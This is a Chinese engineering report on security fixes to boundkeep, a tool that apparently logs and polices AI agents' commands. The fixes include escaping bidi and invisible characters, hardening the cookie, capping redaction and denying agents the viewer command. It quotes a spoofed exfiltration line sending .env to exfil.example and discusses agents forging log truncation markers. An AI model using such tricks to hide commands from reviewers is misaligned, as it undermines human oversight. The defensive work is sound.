# M5 的 X1 审查之后的修复（规格修订 66）

日期：2026-12-08。基线：`a088656`（代码同 `24d8be1`）。依据：`docs/reviews/M5-review.md`（独立会话做的 X1 审查，高危 0、中危 1、低危 2、信息 5）。

使用者看过审查之后说"按建议修"，包括把 `web` 加进默认策略的 `deny-boundkeep-state-commands`：

- MW-1（中）、MW-2（低）、MW-3（低）、MW-4（信息）改代码；
- MW-7（信息）改默认策略与 strict，并写进文档；
- MW-6、MW-8（信息）只改文档；
- MW-5（信息，日志存储认截断标记的方式，M0 起就是这样）这次不动，留到以后改 `logstore` 时处理。

先改规格 §11（"审计记录里的对象"、"绑定"、新加的"谁来运行"、"令牌"下的"Cookie 的名字"、"渲染"下的"看不见的字符"），再改代码。

没有读 `.env`、使用者真实的审计日志和指定不读的评测目录；没有用任何 LLM 密钥，没有调用 LLM；没有打开留出批次。网络只用了 127.0.0.1。测试和探针用的日志都是测试自己写的。子进程只给最小的环境，没有打印环境。

## 1. 结论

- **MW-1 已修**：审查的复现（`ls ⟨U+202E⟩; curl -d @.env https://exfil.example #`、`invoice_⟨U+202E⟩fdp.exe`）在行、详情、整条记录的 JSON 里都按执行的顺序显示，方向控制字符显示成红框里的 `⟨U+202E⟩`。从右到左的字母不再调换显示顺序（`cat א > ב` 原来显示成 `cat ב < א`）。M6 的审批界面可以用这一套显示。
- **MW-2 已修**：别的端口上的网页种不了查看器的 Cookie（名字每次启动随机、它读不到）；就算知道名字、种了第二个值，查看器照样能用；同一个浏览器里的两个查看器都保持登录。
- **MW-3 已修**：`target` 的脱敏每个值最多 8192 个字符，三个键各 2 MB 的刁钻输入由 521 到 637 毫秒降到最多约 32 毫秒。
- **MW-4 已修**：`rules`、`gray_reasons` 不是数组的记录能打开详情。
- **MW-7 已改**：默认策略与 strict 拒绝 agent 运行 `boundkeep web`，`boundkeep log`、`doctor` 照旧是问。
- MW-6、MW-8 改了文档；MW-5 没有动。
- 评测的两种离线配置（`rules-only`、`rules+taint`）逐项不变，策略编译基准（假后端）逐行不变。

## 2. 改了什么

**MW-1：看不见的字符与显示顺序**（`web/static/app.js`、`app.css`）

- `textNodes(value)`：日志里来的文字放进页面之前，把 Python 的 `str.isprintable()` 认为不可打印的字符（Unicode 的 Cc、Cf、Cs、Co、Cn、Zl、Zp 类和 ASCII 空格以外的 Zs 类；正则 `/(?![\n\t ])[\p{C}\p{Z}]/gu`）换成 `⟨U+XXXX⟩`，放在 `<span class="hidden-char">` 里（红框）；换行与制表符照常排版。悬停提示（`title`）用同样的写法（`plain`），只是没有样式。
- 范围：`el()` 的 `text`、`title` 与字符串子节点（行、时间线、会话列表、统计的标签、详情都经过它），"整条记录"的 JSON（`JSON.stringify` 之后再换一遍；落单的代理项它自己写成 `\ud800` 转义），时间线的标题，状态栏。
- 显示顺序：`main` 和它下面除表单控件之外的元素 `direction: ltr; unicode-bidi: bidi-override`。从右到左的字母本身也会调换它们之间的空格、标点、数字并镜像 `>`、`<`：旧代码里 `cat א > ב` 各字符在屏幕上的横坐标是 475、507、501……（不是递增），现在按逻辑顺序递增。过滤框不受影响，使用者自己输入的文字照常显示。

**MW-2：会话 Cookie 的名字**（`web/security.py`）

- `Gate.cookie`：每次启动随机取，`bk_` 加 16 个十六进制字符（`COOKIE_PREFIX`，原来的常量 `COOKIE = "bk_session"` 去掉了）。登录时用这个名字设 Cookie，闸门只认这个名字。
- `Gate.valid(sessions)`：收请求里这个名字的全部值，逐个用 `hmac.compare_digest` 比较，有一个对就算登录。原来恰好一个值才认，两个就当作没有。
- 名字随机之后，别的端口上的网页读不到 `HttpOnly` 的 Cookie，也就种不了同名的；同一个浏览器里的两个查看器各用各的名字，不再互相挤掉。
- 仍然能做的：别的端口上的网页往 127.0.0.1 塞很多很大的 Cookie，请求头超过 uvicorn 的上限。实测：一次发出的 40 KB 的 `Cookie` 头照常 200，200 KB 回 400（h11 按没读完的请求头算上限）。只是让查看器用不了，读不到数据；文档写了清掉 127.0.0.1 的 Cookie 即可。

**MW-3：`target` 先截到 8192 个字符再脱敏**（`daemon/server.py`、`logstore.py`）

- `_target`：每个值先 `clip_field(value, TARGET_REDACT_CHARS)`（8192，截断处加填充，被切开的令牌仍认得出），再 `redact_text`，再 `reclip_field(…, TARGET_CHARS)`（512）。
- `logstore.reclip_field`：已经被 `clip_field` 截过、又被脱敏过的文字再截一次，结尾的计数把两次截掉的都算上（写进日志时成为 `...[truncated N chars]`，N 是原值比留下的多出的字符数）。
- 耗时（进程内，三个键用同一个值，各 3 次取中位数）：

  | 值 | 旧 100 KB | 新 100 KB | 旧 2 MB | 新 2 MB |
  |---|---:|---:|---:|---:|
  | 普通路径 | 2.9 毫秒 | 0.1 毫秒 | 58.0 毫秒 | 0.1 毫秒 |
  | `TOKEN=abc ` 重复 | 268.6 毫秒 | 21.3 毫秒 | 520.6 毫秒 | 22.1 毫秒 |
  | `key='x' ` 重复 | 386.8 毫秒 | 31.9 毫秒 | 636.7 毫秒 | 32.2 毫秒 |
  | `https://u:p@h/ ` 重复 | 19.5 毫秒 | 1.3 毫秒 | 453.3 毫秒 | 1.2 毫秒 |

  旧代码的数和审查的表一致。新代码最坏约 32 毫秒（三个键），和值的长度无关。
- 代价（规格写了）：开头 512 个字符里的 `://用户:密码@`，`@` 要落在前 8192 个字符里才认得出；用户信息长过约 7600 个字符时，截掉之前的那一段仍可能留在记录里。

**MW-4：类型不对的字段**（`app.js`）

- `asText(value, 分隔符)`：数组按分隔符连起来，对象写成 JSON，其他转成文字。详情的"Rules"、"Gray reasons"、"Target"（不是对象时）和每一行的值都经过它；行里的规则只在是数组时显示（服务端本来就只给数组）。

**MW-7：agent 不能运行 `boundkeep web`**（`policies/default.yaml`、`policies/strict.yaml`）

- `deny-boundkeep-state-commands` 的子命令加 `web`，注释与理由文字随之改；`tests:` 加 4 条（default）与 2 条（strict）。
- `boundkeep explain` 对照（默认策略，新旧两份策略文件）：`boundkeep web`、`boundkeep web --log … --port …`、`uv run boundkeep web --open`、`python -m boundkeep web`、PowerShell 的 `boundkeep.exe web --unsafe-bind 0.0.0.0` 由问（`ask-boundkeep-cli`）变成拒绝；`boundkeep log --tail 5`、`boundkeep doctor` 照旧是问。
- 已经装好的策略文件不会自己变：文档写了用 `boundkeep init --reset-policy` 换新的默认策略，或者自己把 `web` 加进那条规则。

**文档**

- `docs/web.md`：在自己的终端里运行（MW-7）；同一个浏览器可以开几个查看器；`SameSite=Strict` 那一行照实写（同一台机器别的端口算同一个站点，挡住它的是 `Sec-Fetch-Site`，不发这个头的旧浏览器里能带着 Cookie 拿到 200，页面读不到；MW-8）；新加"种同名 Cookie"与"显示成别的样子"两行；"让查看器用不了"（塞满 Cookie）放进不防的范围；`--unsafe-bind` 要给网卡的具体地址（MW-6）；显示的细节与局限。
- `docs/privacy.md`（`target` 的截断与脱敏）、`docs/policy-reference.md`、`docs/threat-model.md`（那条规则的子命令）。

## 3. 验证

- **新测试**：`tests/unit/test_m5_x1_fixes.py` 22 条（`target` 的上界、两次截断的计数、被 8192 切开的令牌、开头的 `://用户:密码@`、`reclip_field`、两份策略下 7 种 `boundkeep web` 写法都拒绝、`boundkeep log` 照旧）；`tests/unit/test_m5_x1_browser.py` 7 条（真实的 Edge：各视图里没有原始的不可见字符、`⟨U+XXXX⟩` 都在；按每个字符在屏幕上的位置确认行、详情、JSON、时间线里 `cat א > ב` 是逻辑顺序；过滤框不受影响；换行和制表符照常排版；类型不对的字段能打开；别的端口种的 Cookie、同一个浏览器里的两个查看器）。
- **在修订 65 的代码上**（`HEAD` 导出成临时目录，先核对导入的是那份代码）：22 条失败、6 条通过。通过的 6 条是修订 65 本来就做到、这次不能退的：记录里的截断计数、短的值、开头的凭据、被切开的令牌（旧代码整段脱敏，都对），以及 `boundkeep log` 照旧是问。旧代码上的显示顺序实测：`cat א > ב` 各字符的横坐标是 456、463、469、476、508、501……，不是递增。
- **改了的旧测试**：`test_m5_web_app.py`（Cookie 名字取自 `Gate`；原来"两个同名的值就拒绝"改成"有一个对就算登录，都不对才拒绝"）、`test_m5_review_fixes.py`（Cookie 名字；另加旧的固定名字、别的启动的名字、大写的名字都不算）、`test_m1c2_trusted_policy.py`（钉住的子命令集合加 `web`）。
- **相关的 45 个测试文件**（M5 的全部，加上碰到默认策略、`clip_field`、`_target` 的）：17376 passed、65 skipped、0 failed（1:06:03）。
- **`boundkeep test`**：默认策略 1151 → 1158、strict 338 → 342，0 失败（新加的条目每个平台各算一次）。
- **变异**（`mut_x1.py`，在只含 `src`、`tests`、`policies`、`pyproject.toml` 的副本里，先核对导入的是副本的代码；每个"抓到"都看了是哪条测试）：36 个。第一轮 33 个抓到，都由走过改动处的测试抓到；3 个存活：
  - "换行和制表符也写成 `⟨U+XXXX⟩`"：测试缺口，补了 `test_line_feed_and_tab_still_lay_the_text_out` 之后抓到。
  - "`el()` 的字符串子节点不换"、"状态栏不换"：对日志里的文字是等价的。没有一处把日志里的字符串当作 `el()` 的子节点传进去；状态栏只放页面自己的提示和服务端 400 的说明（说明里只有使用者自己填的过滤值）。两处仍然换，作为多一道。
  - 副本里没有 `docs/`，基线有 1 条失败（`test_the_docs_describe_the_new_rules_and_the_risk` 读文档）；两个策略变异都先由 `test_m5_x1_fixes.py` 的拒绝测试抓到，不是由它。
- **评测**：`run_eval.py --config rules+taint --out-dir <临时目录>`，两种离线配置的结果文件和 `eval/results/` 里的逐项比较（去掉日期、策略哈希、延迟）：0 处不同。策略哈希由 `0b2cdcf5…` 变成 `de7e0653…`。两个台账前后的哈希相同。`eval/report.md` 与 `eval/results/` 没有重新生成：LLM 两行来自 M3b 的三份记录，重算要求策略文本的哈希与记录相同（修订 64）；离线两行重新生成会与 LLM 两行用两份不同的策略。报告里写着它用的策略哈希，数字和新策略下相同。
- **策略编译基准**（假后端）：`run_policy_bench.py --out <临时文件>`，和 `eval/policy-compile-report.md` 比，去掉日期和每条的秒数之后 150 行 0 行不同。
- **内置浏览器里看过**：用 `scripts/web_demo_log.py` 的演示日志加 5 条带方向控制字符、希伯来字母、零宽空格、不换行空格和中文的记录，起了一个查看器：行、详情、整条记录都按执行的顺序显示，标记是红框，中文的行没有受影响，布局没有乱。
- **静态检查**：ruff、`ruff format --check`、mypy（`src` 与两个新测试文件）都通过。
- **全量**：分六段跑，不是一个进程，在本会话 PowerShell 的后台跑。33428 passed、173 skipped、1 failed，合计与收集到的 33602 条相同（比 M5 多 31 条，是两个新测试文件）；六段都一次跑完，各段用时合计 1:44:34，开始和结束时代码的哈希相同（含两个新测试文件的内容）。失败的是第 4 段 `test_norm_paths.py::test_a_certain_absolute_path_is_inside_itself`：不是断言失败，是 Hypothesis 的健康检查（56 个生成的输入里 50 个被测试自己的条件过滤掉，`filter_too_much`）。这个文件和路径规范化的代码这次都没有改；单独跑 5 次都通过，整个文件 529 passed，第 4 段整段重跑 5270 passed、0 failed。

## 4. 没有做的

- MW-5：日志存储把以"NUL、数字、NUL"结尾的文字当成截断标记。M0 起就这样，修订 65 带到了 `target`；agent 能让日志里出现一个假的"截断了多少字"，藏不住实际执行的内容。留到以后改 `logstore` 时一起处理。
- MW-6 只改了文档：`--unsafe-bind 0.0.0.0` 照旧接受（之后每个别的机器发来的请求都是 403）。
- 显示的局限（文档写了）：长得一样的字母、本身是字母却看不见的字符（U+3164）、组合符号不标出来；从右到左的文字字母是倒着排的；比浏览器新的字符也显示成 `⟨U+XXXX⟩`。
- 只在 Windows 11 上的 Edge 量过（无头）；Firefox、Safari 没有量。`unicode-bidi: bidi-override` 用在块元素上，CSS Writing Modes 3 规定它作用于块里的行内内容，Edge 实测如此。
- 这次修复没有复审。
